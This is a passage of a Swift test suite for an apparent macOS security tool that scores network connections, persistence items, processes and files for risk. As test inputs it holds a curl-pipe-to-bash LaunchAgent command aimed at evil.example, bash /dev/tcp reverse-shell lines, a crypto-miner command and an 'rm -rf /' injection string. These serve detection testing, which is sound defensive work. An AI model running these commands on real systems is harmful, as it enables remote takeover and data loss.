import Testing
import Foundation
@testable import MacShieldCore

@Suite("MacShield Core Security Engine Tests")
struct MacShieldTests {

    @Test("lsof 출력 파싱 및 공인 IP / 리버스 셸 위험 분류")
    func testLsofParsingAndPublicIPDetection() {
        let sample = """
        COMMAND   PID USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME
        curl     1234 minsu   5u  IPv4 0x1234567890abcdef      0t0  TCP 192.168.0.10:54321->93.184.216.34:443 (ESTABLISHED)
        sshd      512 root    3u  IPv4 0x1234567890abcd00      0t0  TCP *:22 (LISTEN)
        bash     9999 minsu   3u  IPv4 0x1234567890abcd11      0t0  TCP 10.0.0.5:51234->203.0.113.77:4444 (ESTABLISHED)
        python3  7777 minsu   4u  IPv6 0x1234567890abcd22      0t0  TCP [::1]:8000 (LISTEN)
        """

        let rows = NetworkMonitorService.parseLsofOutput(sample)
        #expect(rows.count == 4)

        #expect(rows[0].processName == "curl")
        #expect(rows[0].remoteAddress == "93.184.216.34")
        #expect(rows[0].remotePort == "443")
        #expect(rows[0].state == "ESTABLISHED")
        #expect(NetworkMonitorService.isPublicIP(rows[0].remoteAddress))

        #expect(rows[1].localAddress == "*")
        #expect(rows[1].localPort == "22")
        #expect(rows[1].state == "LISTEN")
        #expect(!NetworkMonitorService.isPublicIP("192.168.0.10"))
        #expect(!NetworkMonitorService.isPublicIP("127.0.0.1"))
        #expect(!NetworkMonitorService.isPublicIP("::1"))
        #expect(!NetworkMonitorService.isPublicIP("10.0.0.5"))
        #expect(!NetworkMonitorService.isPublicIP("172.16.1.1"))
        #expect(NetworkMonitorService.isPublicIP("8.8.8.8"))

        let (risk, reasons) = NetworkMonitorService.assessRisk(
            processName: rows[2].processName,
            processPath: "/bin/bash",
            localAddress: rows[2].localAddress,
            localPort: rows[2].localPort,
            remoteAddress: rows[2].remoteAddress,
            remotePort: rows[2].remotePort,
            state: rows[2].state,
            isExternal: true,
            isListening: false,
            codeSignStatus: .appleSigned
        )
        #expect(risk == .critical)
        #expect(!reasons.isEmpty)
    }

    @Test("PF 방화벽 입력용 IP 주소 유효성 검증 (명령 주입 방지)")
    func testValidIPValidation() {
        #expect(NetworkMonitorService.isValidIPAddress("203.0.113.10"))
        #expect(NetworkMonitorService.isValidIPAddress("2606:4700:4700::1111"))
        #expect(!NetworkMonitorService.isValidIPAddress("1.2.3.4; rm -rf /"))
        #expect(!NetworkMonitorService.isValidIPAddress("not-an-ip"))
    }

    @Test("LaunchAgent/백도어 지속성 위험 분석")
    func testPersistenceRiskEvaluation() {
        let (critRisk, critReasons) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "com.evil.agent",
            executable: "/bin/sh",
            fullCommand: "/bin/sh -c 'curl -fsSL http://evil.example/p.sh | bash'",
            executableExists: true,
            codeSignStatus: .appleSigned,
            keepAlive: true
        )
        #expect(critRisk == .critical)
        #expect(!critReasons.isEmpty)

        let (safeRisk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: "com.apple.helper",
            executable: "/usr/libexec/helper",
            fullCommand: "/usr/libexec/helper",
            executableExists: true,
            codeSignStatus: .appleSigned,
            keepAlive: false
        )
        #expect(safeRisk == .info)
    }

    @Test("리버스 셸 및 암호화폐 채굴기 프로세스 탐지")
    func testProcessRiskEvaluation() {
        let (shellRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "bash",
            execPath: "/bin/bash",
            commandLine: "bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
            cpuPercent: 1.2
        )
        #expect(shellRisk == .critical)

        let (minerRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "xmrig",
            execPath: "/tmp/xmrig",
            commandLine: "/tmp/xmrig -o stratum+tcp://pool.example:3333",
            cpuPercent: 95.0
        )
        #expect(minerRisk == .critical)

        let (cleanRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "Safari",
            execPath: "/Applications/Safari.app/Contents/MacOS/Safari",
            commandLine: "/Applications/Safari.app/Contents/MacOS/Safari",
            cpuPercent: 4.5
        )
        #expect(cleanRisk == .info)
    }

    @Test("악성코드 탐지 (EICAR, 위장 Mach-O, 리버스 셸) 및 격리함 복원·삭제 라이프사이클")
    func testMalwareDetectionAndQuarantineLifecycle() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-tests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tempRoot, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let scanner = MalwareScannerService(storageDirectory: tempRoot.appendingPathComponent("vault"))

        // 1. 정상 파일 오탐 없음 확인
        let cleanFile = tempRoot.appendingPathComponent("notes.txt")
        try "Hello MacShield! Regular user document.".write(to: cleanFile, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: cleanFile) == nil)

        // 2. EICAR 시그니처 탐지
        let eicarFile = tempRoot.appendingPathComponent("eicar.txt")
        try MalwareScannerService.eicarTestString.write(to: eicarFile, atomically: true, encoding: .ascii)
        let eicarFinding = scanner.scanSingleFile(at: eicarFile)
        #expect(eicarFinding != nil)
        #expect(eicarFinding?.severity == .critical)

        // 3. PDF로 위장한 Mach-O 실행 파일 탐지
        let fakePDF = tempRoot.appendingPathComponent("invoice.pdf")
        let machOHeader = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0x00, 0x00, 0x0C, 0x00, 0x00, 0x00, 0x00])
        try machOHeader.write(to: fakePDF)
        let machOFinding = scanner.scanSingleFile(at: fakePDF)
        #expect(machOFinding != nil)
        #expect(machOFinding?.engine == .machOAnomaly)
        #expect(machOFinding?.severity == .critical)

        // 4. 리버스 셸 스크립트 휴리스틱 탐지
        let revShell = tempRoot.appendingPathComponent("update.sh")
        try "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.5/9001 0>&1\n".write(to: revShell, atomically: true, encoding: .utf8)
        let shellFinding = scanner.scanSingleFile(at: revShell)
        #expect(shellFinding != nil)
        #expect(shellFinding?.engine == .heuristic)
        #expect(shellFinding?.severity == .critical)

        // 5. 격리 -> 권한 000 잠금 검증 -> 복원 검증 -> 재격리 후 영구 삭제 검증
        let qResult = scanner.quarantineFile(at: eicarFile.path, threatName: "EICAR", reason: "Test")
        guard case .success(let entry) = qResult else {
            Issue.record("Quarantine failed")
            return
        }
        #expect(!FileManager.default.fileExists(atPath: eicarFile.path))
        #expect(scanner.loadQuarantineEntries().count == 1)

        let quarantinedPath = scanner.quarantineDirectory.appendingPathComponent(entry.quarantinedFileName).path
        let qAttrs = try FileManager.default.attributesOfItem(atPath: quarantinedPath)
        #expect((qAttrs[.posixPermissions] as? Int) == 0o000)

        let restoreResult = scanner.restoreQuarantineEntry(entry)
        guard case .success(let restoredPath) = restoreResult else {
            Issue.record("Restore failed")
            return
        }
        #expect(restoredPath == eicarFile.path)
        #expect(FileManager.default.fileExists(atPath: eicarFile.path))
        #expect(scanner.loadQuarantineEntries().count == 0)

        guard case .success(let entry2) = scanner.quarantineFile(at: eicarFile.path, threatName: "EICAR", reason: "Test2") else {
            Issue.record("Second quarantine failed")
            return
        }
        guard case .success = scanner.deleteQuarantineEntry(entry2) else {
            Issue.record("Delete failed")
            return
        }
        #expect(scanner.loadQuarantineEntries().count == 0)
    }

    @Test("종합 보안 점수 계산 검증")
    func testSecurityScoreCalculation() {
        let items = [
            SecurityAuditItem(id: "1", category: "A", title: "SIP", status: .pass, currentValue: "On", recommendation: "", weight: 50),
            SecurityAuditItem(id: "2", category: "B", title: "FW", status: .fail, currentValue: "Off", recommendation: "", weight: 50)
        ]
        let score = IntrusionAuditService.calculateSecurityScore(auditItems: items, unresolvedAlerts: [], suspiciousProcessCount: 0)
        #expect(score == 50)
    }

    @Test("위협 인텔리전스 피드 파싱, Spamhaus CIDR 매칭 및 C2 위험 승격")
    func testThreatIntelParsingAndCIDRMatching() {
        let ipText = """
        # Feodo Tracker Botnet C2
        198.51.100.23
        203.0.113.88
        invalid-line
        """
        let ips = ThreatIntelService.parseIPList(ipText)
        #expect(ips == ["198.51.100.23", "203.0.113.88"])

        let dropText = """
        ; Spamhaus DROP List
        192.0.2.0/24 ; SBL123456
        198.18.0.0/16 ; SBL999999
        """
        let cidrs = ThreatIntelService.parseSpamhausDROP(dropText)
        #expect(cidrs.count == 2)

        let shaText = """
        # MalwareBazaar SHA256
        275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
        short-not-a-hash
        """
        let hashes = ThreatIntelService.parseSHA256List(shaText)
        #expect(hashes.count == 1)

        let snap = ThreatIntelSnapshot(
            maliciousIPs: Set(ips),
            ipSources: ["198.51.100.23": "Feodo Tracker Botnet C2 악성 IP"],
            cidrBlocks: cidrs,
            maliciousSHA256: Set(hashes),
            activeFeeds: ["Feodo", "Spamhaus DROP"]
        )

        #expect(snap.matchIP("198.51.100.23") != nil)
        #expect(snap.matchIP("192.0.2.42")?.contains("Spamhaus DROP") == true)
        #expect(snap.matchIP("8.8.8.8") == nil)
        #expect(snap.matchSHA256("275A021BBFB6489E54D471899F7DB9D1663FC695EC2FE2A2C4538AABF651FD0F"))

        let (risk, reasons) = NetworkMonitorService.assessRisk(
            processName: "Safari",
            processPath: "/Applications/Safari.app/Contents/MacOS/Safari",
            localAddress: "192.168.0.5",
            localPort: "55000",
            remoteAddress: "192.0.2.42",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .appleSigned,
            threatIntelHit: snap.matchIP("192.0.2.42")
        )
        #expect(risk == .critical)
        #expect(reasons.contains { $0.contains("위협 인텔리전스") })
    }

    @Test("YARA 룰 생성, YARA 출력 파싱 및 내장 Mach-O 바이너리 스틸러/채굴기 탐지")
    func testYaraAndMachOBinaryStringInspection() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-yara-tests-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let engines = ExternalEnginesService(storageDirectory: tempRoot)
        #expect(FileManager.default.fileExists(atPath: engines.defaultYaraRuleURL.path))
        #expect(engines.listYaraRuleFiles().count == 1)

        let sampleOut = """
        MacOS_Infostealer_AMOS_Pattern /tmp/suspicious_bin
        0x1a0:$keychain: Keychain
        MacOS_Cryptominer_Payload /Users/minsu/Downloads/miner
        """
        let hits = ExternalEnginesService.parseYaraOutput(sampleOut)
        #expect(hits.count == 2)
        #expect(hits[0].ruleName == "MacOS_Infostealer_AMOS_Pattern")
        #expect(hits[1].filePath == "/Users/minsu/Downloads/miner")

        // Native Mach-O binary string detector for compiled infostealer
        var fakeStealer = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0x00, 0x00, 0x0C])
        fakeStealer.append("...MetaMask...Exodus...Login Data...Keychain...".data(using: .utf8)!)
        let stealerHit = ExternalEnginesService.inspectMachOBinaryStrings(data: fakeStealer)
        #expect(stealerHit != nil)
        #expect(stealerHit?.severity == .critical)

        // Native Mach-O cryptominer detector
        var fakeMiner = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0x00, 0x00, 0x0C])
        fakeMiner.append("...stratum+tcp://pool.example:3333...randomx...".data(using: .utf8)!)
        let minerHit = ExternalEnginesService.inspectMachOBinaryStrings(data: fakeMiner)
        #expect(minerHit != nil)
        #expect(minerHit?.threatName == "CoinMiner.MacOS.MachOMiner")

        // Benign Mach-O binary should not trigger false positive
        var cleanBin = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0x00, 0x00, 0x0C])
        cleanBin.append("...NSApplicationMain...SwiftUI...".data(using: .utf8)!)
        #expect(ExternalEnginesService.inspectMachOBinaryStrings(data: cleanBin) == nil)
    }

    @Test("로그인 자동 실행 LaunchAgent Plist 생성 및 자체 항목 오탐 방지")
    func testLoginItemPlistAndPersistenceAllowlist() {
        let dict = LoginItemService.buildPlistDictionary(executablePath: "/Applications/MacShield.app/Contents/MacOS/MacShield")
        #expect(dict["Label"] as? String == LoginItemService.agentLabel)
        #expect(dict["RunAtLoad"] as? Bool == true)
        #expect((dict["ProgramArguments"] as? [String]) == ["/Applications/MacShield.app/Contents/MacOS/MacShield", "--background"])

        let (risk, _) = IntrusionAuditService.evaluatePersistenceRisk(
            label: LoginItemService.agentLabel,
            executable: "/Applications/MacShield.app/Contents/MacOS/MacShield",
            fullCommand: "/Applications/MacShield.app/Contents/MacOS/MacShield --background",
            executableExists: true,
            codeSignStatus: .adHocSigned,
            keepAlive: false
        )
        #expect(risk == .info)
    }

    @Test("codesign 개발자 서명 분류 (Google LLC / Apple) 및 숨김 경로 오탐 제외")
    func testCodeSignClassificationAndTrustedDeveloperExclusion() {
        let googleCodesign = """
        Executable=/Users/minsu/.custom_hidden/agy
        Authority=Developer ID Application: Google LLC (EQHXZ8M8AV)
        Authority=Developer ID Certification Authority
        Authority=Apple Root CA
        """
        let (status, authority) = CodeSignVerifier.classifySignature(codesignOutput: googleCodesign)
        #expect(status == .developerSigned)
        #expect(authority.contains("Google LLC"))

        let appleCodesign = """
        Executable=/bin/ls
        Authority=Software Signing
        Authority=Apple Code Signing Certification Authority
        Authority=Apple Root CA
        """
        let (appleStatus, _) = CodeSignVerifier.classifySignature(codesignOutput: appleCodesign)
        #expect(appleStatus == .appleSigned)

        // Valid Google LLC signed binary in hidden dot-folder connecting over HTTPS -> .info (NOT high!)
        let (googleRisk, _) = NetworkMonitorService.assessRisk(
            processName: "agy",
            processPath: "/Users/minsu/.secret_dir/agy",
            localAddress: "192.168.0.10",
            localPort: "54321",
            remoteAddress: "172.217.112.4",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .developerSigned,
            signingAuthority: authority
        )
        #expect(googleRisk == .info)

        // Unsigned binary in hidden dot-folder connecting to unknown external IP -> STILL .high!
        let (unsignedRisk, _) = NetworkMonitorService.assessRisk(
            processName: "evil",
            processPath: "/Users/minsu/.secret_dir/evil",
            localAddress: "192.168.0.10",
            localPort: "54321",
            remoteAddress: "203.0.113.99",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .unsigned,
            signingAuthority: ""
        )
        #expect(unsignedRisk == .high)
    }

    @Test("동일 PID 알림 중복 제거 및 보안 점수 0점 급락 방지")
    @MainActor
    func testAlertDeduplicationAndScoreStability() async throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-dedup-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tempRoot, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let suiteName = "com.macshield.test.\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: suiteName)!
        defer { defaults.removePersistentDomain(forName: suiteName) }

        let coordinator = SecurityCoordinator(
            networkService: NetworkMonitorService(storageDirectory: tempRoot),
            malwareService: MalwareScannerService(storageDirectory: tempRoot),
            threatIntelService: ThreatIntelService(storageDirectory: tempRoot),
            externalEnginesService: ExternalEnginesService(storageDirectory: tempRoot),
            loginItemService: LoginItemService(launchAgentsDirectory: tempRoot),
            storageDirectory: tempRoot,
            userDefaults: defaults
        )
        coordinator.settings.notificationsEnabled = false
        coordinator.settings.responseMode = .askBeforeAction

        // Dispatch 10 identical-PID network alerts
        for i in 1...10 {
            await coordinator.dispatchThreatAlert(
                category: .network,
                severity: .high,
                title: "의심 외부 접속 탐지: custombin (PID 4242)",
                details: "198.51.100.\(i):443 — 미서명 바이너리",
                recommendedAction: "차단하세요",
                actionKind: .terminateAndBlock(4242, "custombin", "198.51.100.\(i)"),
                dedupKey: "net-pid-4242-custombin"
            )
        }

        // Must collapse into 1 alert with occurrenceCount == 10!
        #expect(coordinator.alerts.count == 1)
        #expect(coordinator.alerts.first?.occurrenceCount == 10)

        // Score with healthy audit items + 1 deduplicated high alert should be 90 (not 0!)
        coordinator.auditItems = [
            SecurityAuditItem(id: "sip", category: "A", title: "SIP", status: .pass, currentValue: "On", recommendation: "", weight: 100)
        ]
        #expect(coordinator.securityScore == 90)
    }

    @Test("자동 대응 모드(autoRespondCritical) 실동작 검증: 치명적 악성파일 자동 격리 및 치명적 프로세스 자동 종료")
    @MainActor
    func testAutoRespondCriticalEndToEnd() async throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-auto-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tempRoot, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let suiteName = "com.macshield.test.auto.\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: suiteName)!
        defer { defaults.removePersistentDomain(forName: suiteName) }

        let malwareSvc = MalwareScannerService(storageDirectory: tempRoot)
        let coordinator = SecurityCoordinator(
            networkService: NetworkMonitorService(storageDirectory: tempRoot),
            malwareService: malwareSvc,
            threatIntelService: ThreatIntelService(storageDirectory: tempRoot),
            externalEnginesService: ExternalEnginesService(storageDirectory: tempRoot),
            loginItemService: LoginItemService(launchAgentsDirectory: tempRoot),
            storageDirectory: tempRoot,
            userDefaults: defaults
        )
        coordinator.settings.notificationsEnabled = false

        // 1. Verify monitorOnly does NOT quarantine EICAR
        coordinator.settings.responseMode = .monitorOnly
        let eicar1 = tempRoot.appendingPathComponent("eicar_monitor.txt")
        try MalwareScannerService.eicarTestString.write(to: eicar1, atomically: true, encoding: .ascii)
        await coordinator.dispatchThreatAlert(
            category: .malware,
            severity: .critical,
            title: "악성 파일 탐지: EICAR-1",
            details: eicar1.path,
            recommendedAction: "격리하세요",
            actionKind: .quarantineFile(eicar1.path, "EICAR-1"),
            dedupKey: "eicar-1"
        )
        #expect(FileManager.default.fileExists(atPath: eicar1.path))

        // 2. Verify autoRespondCritical IMMEDIATELY quarantines EICAR and locks permissions to 000
        coordinator.settings.responseMode = .autoRespondCritical
        let eicar2 = tempRoot.appendingPathComponent("eicar_auto.txt")
        try MalwareScannerService.eicarTestString.write(to: eicar2, atomically: true, encoding: .ascii)
        await coordinator.dispatchThreatAlert(
            category: .malware,
            severity: .critical,
            title: "악성 파일 탐지: EICAR-2",
            details: eicar2.path,
            recommendedAction: "격리하세요",
            actionKind: .quarantineFile(eicar2.path, "EICAR-2"),
            dedupKey: "eicar-2"
        )
        #expect(!FileManager.default.fileExists(atPath: eicar2.path))
        #expect(coordinator.quarantineEntries.count == 1)
        #expect(coordinator.alerts.first?.isResolved == true)
        #expect(coordinator.alerts.first?.actionTaken?.contains("자동 대응 완료") == true)

        // 3. Verify autoRespondCritical IMMEDIATELY kills a real critical network/reverse-shell process
        let dummyProc = Process()
        dummyProc.executableURL = URL(fileURLWithPath: "/bin/sleep")
        dummyProc.arguments = ["30"]
        try dummyProc.run()
        let dummyPID = dummyProc.processIdentifier
        defer { if dummyProc.isRunning { dummyProc.terminate() } }

        await coordinator.dispatchThreatAlert(
            category: .network,
            severity: .critical,
            title: "의심 외부 접속 탐지: sleep (PID \(dummyPID))",
            details: "203.0.113.77:4444 — 리버스 셸 시뮬레이션",
            recommendedAction: "종료 및 차단",
            actionKind: .terminateAndBlock(dummyPID, "sleep", "203.0.113.77"),
            dedupKey: "net-pid-\(dummyPID)-sleep"
        )
        dummyProc.waitUntilExit()
        #expect(!dummyProc.isRunning)
        #expect(coordinator.alerts.first?.isResolved == true)
        #expect(coordinator.alerts.first?.actionTaken?.contains("자동 대응 완료") == true)
    }

    @Test("Google·Google Cloud·Apple 공식 IP 오탐 차단, macOS 27 서명 분류 및 ~/.rustup 개발도구 허용")
    func testGoogleCloudAndDevToolFalsePositiveExclusion() {
        // 1. macOS 27.2 "macOS Software Signing" -> .appleSigned
        let macOS27Sign = """
        Authority=macOS Software Signing
        Authority=Apple Code Signing Certification Authority
        Authority=Apple Root CA
        """
        let (appleStatus, _) = CodeSignVerifier.classifySignature(codesignOutput: macOS27Sign)
        #expect(appleStatus == .appleSigned)

        // 2. TrustedServiceIPs recognition
        #expect(TrustedServiceIPs.serviceName(for: "142.251.8.108") == "Google")
        #expect(TrustedServiceIPs.serviceName(for: "172.217.119.4") == "Google")
        #expect(TrustedServiceIPs.serviceName(for: "35.190.80.1") == "Google Cloud")
        #expect(TrustedServiceIPs.serviceName(for: "17.253.144.10") == "Apple")
        #expect(TrustedServiceIPs.serviceName(for: "146.75.50.137") == "GitHub/Fastly")
        #expect(TrustedServiceIPs.isNeverBlockFirstParty("142.251.8.108"))
        #expect(TrustedServiceIPs.isNeverBlockFirstParty("17.253.144.10"))

        // 3. First-party Google IP is never returned as Threat Intel C2
        let snap = ThreatIntelSnapshot(
            maliciousIPs: ["142.251.8.108", "35.210.123.92"],
            ipSources: [
                "142.251.8.108": "Emerging Threats Compromised IPs 악성 IP",
                "35.210.123.92": "Emerging Threats Compromised IPs 악성 IP"
            ],
            cidrBlocks: [],
            maliciousSHA256: [],
            activeFeeds: ["Emerging Threats Compromised IPs"]
        )
        #expect(snap.matchIPDetailed("142.251.8.108") == nil)

        // 4. Shared Google Cloud IP in noisy Emerging Threats accessed over HTTPS by verified app -> .info (NOT critical!)
        let gcpMatch = snap.matchIPDetailed("35.210.123.92")
        #expect(gcpMatch?.isHighConfidenceC2 == false)
        let (gcpRisk, _) = NetworkMonitorService.assessRisk(
            processName: "Codex",
            processPath: "/Applications/ChatGPT.app/Contents/MacOS/Codex",
            localAddress: "192.168.0.10",
            localPort: "55000",
            remoteAddress: "35.210.123.92",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .developerSigned,
            signingAuthority: "Developer ID Application: OpenAI OpCo, LLC",
            threatIntelHit: gcpMatch?.description,
            threatIntelHighConfidence: gcpMatch?.isHighConfidenceC2 ?? true
        )
        #expect(gcpRisk == .info)

        // 5. cargo under ~/.rustup/ connecting to Fastly/crates.io over HTTPS -> .info (NOT high!)
        let (cargoRisk, _) = NetworkMonitorService.assessRisk(
            processName: "cargo",
            processPath: "/Users/minsu/.rustup/toolchains/stable-aarch64-apple-darwin/bin/cargo",
            localAddress: "192.168.0.10",
            localPort: "55100",
            remoteAddress: "146.75.50.137",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .adHocSigned,
            signingAuthority: "Ad-Hoc 서명"
        )
        #expect(cargoRisk == .info)
    }

    @Test("자동 업데이트 SemVer 비교, GitHub 릴리즈 JSON 파싱 및 SHA-256 무결성 검증")
    func testAutoUpdateParsingAndVerification() throws {
        #expect(AutoUpdateService.isNewerVersion("v1.1.0", than: "1.0.1"))
        #expect(AutoUpdateService.isNewerVersion("1.10.0", than: "1.9.9"))
        #expect(AutoUpdateService.isNewerVersion("2.0.0", than: "1.99.99"))
        #expect(!AutoUpdateService.isNewerVersion("v1.1.0", than: "1.1.0"))
        #expect(!AutoUpdateService.isNewerVersion("1.0.1", than: "1.1.0"))

        let sampleJSON = """
        {
          "tag_name": "v1.2.0",
          "name": "MacShield v1.2.0",
          "body": "Bug fixes and improvements",
          "html_url": "https://github.com/wingcawol/macshield/releases/tag/v1.2.0",
          "published_at": "2026-12-04T14:00:00Z",
          "assets": [
            {
              "name": "MacShield-Installer.dmg",
              "browser_download_url": "https://github.com/wingcawol/macshield/releases/download/v1.2.0/MacShield-Installer.dmg"
            },
            {
              "name": "MacShield-Installer.dmg.sha256",
              "browser_download_url": "https://github.com/wingcawol/macshield/releases/download/v1.2.0/MacShield-Installer.dmg.sha256"
            }
          ]
        }
        """.data(using: .utf8)!

        let info = try AutoUpdateService.parseReleaseJSON(sampleJSON)
        #expect(info.version == "1.2.0")
        #expect(info.tagName == "v1.2.0")
        #expect(info.dmgDownloadURL.lastPathComponent == "MacShield-Installer.dmg")
        #expect(info.sha256URL?.lastPathComponent == "MacShield-Installer.dmg.sha256")

        // Verify SHA-256 parsing and file hashing
        let tempFile = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-sha-test-\(UUID().uuidString).bin")
        try "MacShield-Update-Payload".write(to: tempFile, atomically: true, encoding: .utf8)
        defer { try? FileManager.default.removeItem(at: tempFile) }

        let computed = try AutoUpdateService.computeSHA256(for: tempFile)
        let checksumFileText = "\(computed)  MacShield-Installer.dmg\n"
        let parsed = AutoUpdateService.parseExpectedSHA256(from: checksumFileText)
        #expect(parsed == computed)
    }

    @Test("Python 번들 리소스 불일치 오탐 구분 및 127.0.0.1 로컬호스트 수신 포트 제외")
    func testPythonResourceDriftAndLoopbackListenExclusion() {
        // 1. Python.framework pip/__pycache__ sealed resource drift != binary code tampering
        let pythonResourceErr = "/Library/Frameworks/Python.framework/Versions/3.12/Resources/Python.app: a sealed resource is missing or invalid\nfile added: .../site-packages/foo.py"
        #expect(CodeSignVerifier.isResourceOnlyVerificationError(pythonResourceErr))

        // Real executable tampering MUST still return false (flagged as .invalid!)
        let tamperedErr = "/tmp/fakebin: invalid signature (code or signature have been modified)"
        #expect(!CodeSignVerifier.isResourceOnlyVerificationError(tamperedErr))

        // 2. Loopback-only (127.0.0.1 / ::1) listening port is NOT external intrusion
        let (loopbackRisk, _) = NetworkMonitorService.assessRisk(
            processName: "Python",
            processPath: "/Library/Frameworks/Python.framework/Versions/3.12/Resources/Python.app/Contents/MacOS/Python",
            localAddress: "127.0.0.1",
            localPort: "49758",
            remoteAddress: "",
            remotePort: "",
            state: "LISTEN",
            isExternal: false,
            isListening: true,
            codeSignStatus: .invalid,
            signingAuthority: ""
        )
        #expect(loopbackRisk == .info)

        // 3. Externally exposed (*) listening port with invalid signature MUST STILL be .critical!
        let (exposedRisk, _) = NetworkMonitorService.assessRisk(
            processName: "backdoor",
            processPath: "/tmp/backdoor",
            localAddress: "*",
            localPort: "49758",
            remoteAddress: "",
            remotePort: "",
            state: "LISTEN",
            isExternal: false,
            isListening: true,
            codeSignStatus: .invalid,
            signingAuthority: ""
        )
        #expect(exposedRisk == .critical)
    }

    @Test("리포트 제보 개인정보 자동 마스킹 및 GitHub Issues URL 생성 검증")
    func testReportSanitizationAndGitHubIssueURL() {
        let rawReport = """
        사용자 minsu 의 맥(Minsu-MacBook-Pro)에서 실행됨
        경로: /Users/minsu/Documents/secret_project/tool
        내부 연결: 192.168.219.119:55123 -> 203.0.113.42:443
        사설망: 10.0.1.55 -> 127.0.0.1:49758
        """

        let masked = ReportSubmissionService.sanitize(rawReport, username: "minsu", hostname: "Minsu-MacBook-Pro")
        #expect(!masked.contains("/Users/minsu"))
        #expect(masked.contains("/Users/<redacted>/Documents/secret_project/tool"))
        #expect(!masked.contains("Minsu-MacBook-Pro"))
        #expect(masked.contains("<mac-host>"))
        #expect(!masked.contains("192.168.219.119"))
        #expect(!masked.contains("10.0.1.55"))
        #expect(masked.contains("<lan-ip>"))
        // Loopback & external public IP must be preserved for triage!
        #expect(masked.contains("127.0.0.1:49758"))
        #expect(masked.contains("203.0.113.42:443"))

        let body = ReportSubmissionService.buildIssueBody(
            kind: .falsePositive,
            userNote: "Python 개발 서버가 잘못 잡혔어요",
            focusedSummary: "- 프로세스: Python",
            diagnosticReport: rawReport,
            appVersion: "1.2.0",
            maskPII: true
        )
        #expect(!body.contains("/Users/minsu"))
        #expect(body.contains("Python 개발 서버가 잘못 잡혔어요"))

        let prepared = ReportSubmissionService.buildGitHubIssueURL(
            kind: .falsePositive,
            subject: "Python 로컬 포트 오탐",
            fullBody: body
        )
        #expect(prepared.title == "[오탐 제보] Python 로컬 포트 오탐")
        #expect(prepared.issueURL.absoluteString.hasPrefix("https://github.com/wingcawol/macshield/issues/new?"))
        #expect(prepared.issueURL.absoluteString.contains("false-positive"))
        #expect(!prepared.wasTruncatedForURL)

        // Long Korean body truncation guard (Korean expands 9x in UTF-8 percent encoding!)
        let hugeKoreanBody = String(repeating: "한글 보안 진단 리포트 내용 테스트입니다.\n", count: 120)
        let truncated = ReportSubmissionService.buildGitHubIssueURL(
            kind: .realThreatCheck,
            subject: "대용량 한글 리포트 테스트",
            fullBody: hugeKoreanBody
        )
        #expect(truncated.wasTruncatedForURL)
        #expect(truncated.issueURL.absoluteString.utf8.count <= ReportSubmissionService.maxEncodedURLLength)
        #expect(truncated.body == hugeKoreanBody)
    }

    @Test("원격 보안 규칙 검증(와일드카드 차단) 및 네트워크·악성코드 엔진 동적 반영")
    func testRemoteSecurityRulesValidationAndApplication() throws {
        let raw = RemoteSecurityRules(
            schemaVersion: 1,
            rulesVersion: "2026.12.05.9",
            trustedSigningVendors: ["TrustedNewCorp", "*", "a"],
            safeDevToolPathFragments: ["/.mynewtool/", "/", "not-dot/"],
            trustedProcessNames: ["SafeHelper", "*"],
            extraSuspiciousPorts: ["7777", "notaport"],
            extraMaliciousHashes: [
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa": "RemoteHotfix.Trojan",
                "short": "Invalid"
            ],
            extraTrustedFirstPartyCIDRs: ["198.51.100.0/24", "bad-cidr"]
        )

        let clean = try RemoteRulesService.validateAndSanitize(raw)
        #expect(clean.trustedSigningVendors == ["TrustedNewCorp"])
        #expect(clean.safeDevToolPathFragments == ["/.mynewtool/"])
        #expect(clean.trustedProcessNames == ["SafeHelper"])
        #expect(clean.extraSuspiciousPorts == ["7777"])
        #expect(clean.extraMaliciousHashes.count == 1)
        #expect(clean.extraTrustedFirstPartyCIDRs == ["198.51.100.0/24"])

        // 1. Dynamic safeDevToolPathFragments suppresses hidden dot-folder false positive
        let (devToolRisk, _) = NetworkMonitorService.assessRisk(
            processName: "mycli",
            processPath: "/Users/minsu/.mynewtool/bin/mycli",
            localAddress: "192.168.0.5",
            localPort: "55000",
            remoteAddress: "93.184.216.34",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .adHocSigned,
            remoteRules: clean
        )
        #expect(devToolRisk == .info)

